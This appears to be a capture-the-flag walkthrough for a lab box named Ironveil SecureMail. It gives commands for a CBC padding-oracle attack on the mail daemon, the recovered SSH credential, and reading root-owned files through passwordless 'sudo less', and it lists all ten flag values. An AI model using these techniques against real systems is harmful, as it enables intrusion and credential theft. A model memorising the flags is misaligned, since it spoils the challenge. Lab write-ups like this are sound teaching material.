# Ironveil Systems -- SecureMail: live-platform walkthrough

Verified 2026-12-17 against a real instance provisioned through
`ctf-orchestrator`'s own `/instances` API (docker backend), with a
throwaway `team_secret`. No bugs found -- every one of the 10 flags
works end to end over the real network, including two genuine CBC
padding-oracle attacks against the daemon's real production key (no
key or IV ever read).

## Verified chain

```
docker build -t ctf-boxes/ironveil-expert-securemail:latest -f docker/Dockerfile .
docker run -d -e CTF_SECRET=<team_secret> -p 7435:7435 -p 22:22 ctf-boxes/ironveil-expert-securemail:latest
```

**Flags 1, 3** -- plain recon:
```
connect -> banner: Recon flag: HLC{4db22473ba}
STATUS            -> Flag: HLC{de154ff053}
```

**Flag 4** -- real single-block CBC padding-oracle attack against
`SAMPLE`. `UNWRAP <hex>` replies `OK`/`ERR` depending only on whether
the trailing block's PKCS#7 padding is valid once decrypted under the
real key -- enough on its own to recover plaintext one byte at a time,
no key or IV used:
```
python3 scripts/padding_oracle_attack.py <host> 7435 SAMPLE
# -> HLC{7b013765e9}
```

**Flag 5** -- the same attack against `INBOX`, the real multi-block
ops-mail envelope, decrypted block by block:
```
python3 scripts/padding_oracle_attack.py <host> 7435 INBOX
# -> ADMIN CREDENTIALS -- OPS MAIL RELAY
#    User: svc_securemail  Pass: CBC-Oracle-Fatal1
#    Flag: HLC{59284ebc7f}
```

**Flag 2** -- `strings` on the stripped binary, via the leaked SSH
credential:
```
ssh svc_securemail@<host>   # password: CBC-Oracle-Fatal1
strings /opt/securemaild | grep HLC   # -> HLC{de64c47fba}
```

**Flags 6, 7** -- plain files in the service account's home:
```
cat user.txt    # HLC{81d29e669b}
cat notes.txt   # states Flag 7 directly: HLC{d5b2abc058}
                # also discloses: passwordless sudo on /usr/bin/less
```

**Flags 8, 9, 10** -- `sudo less` directly on root-owned files (no
shell-escape needed, sudo alone bypasses the read permission):
```
sudo less /var/log/securemail_ops.log   # HLC{ba0732dca9}
sudo less /root/audit_notes.txt          # HLC{6402427957}
sudo less /root/root.txt                 # HLC{9182816e5c}
```

All 10 values were cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}").hexdigest()[:10]` computed
independently in Python -- exact match for every flag, confirming
these validate correctly against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
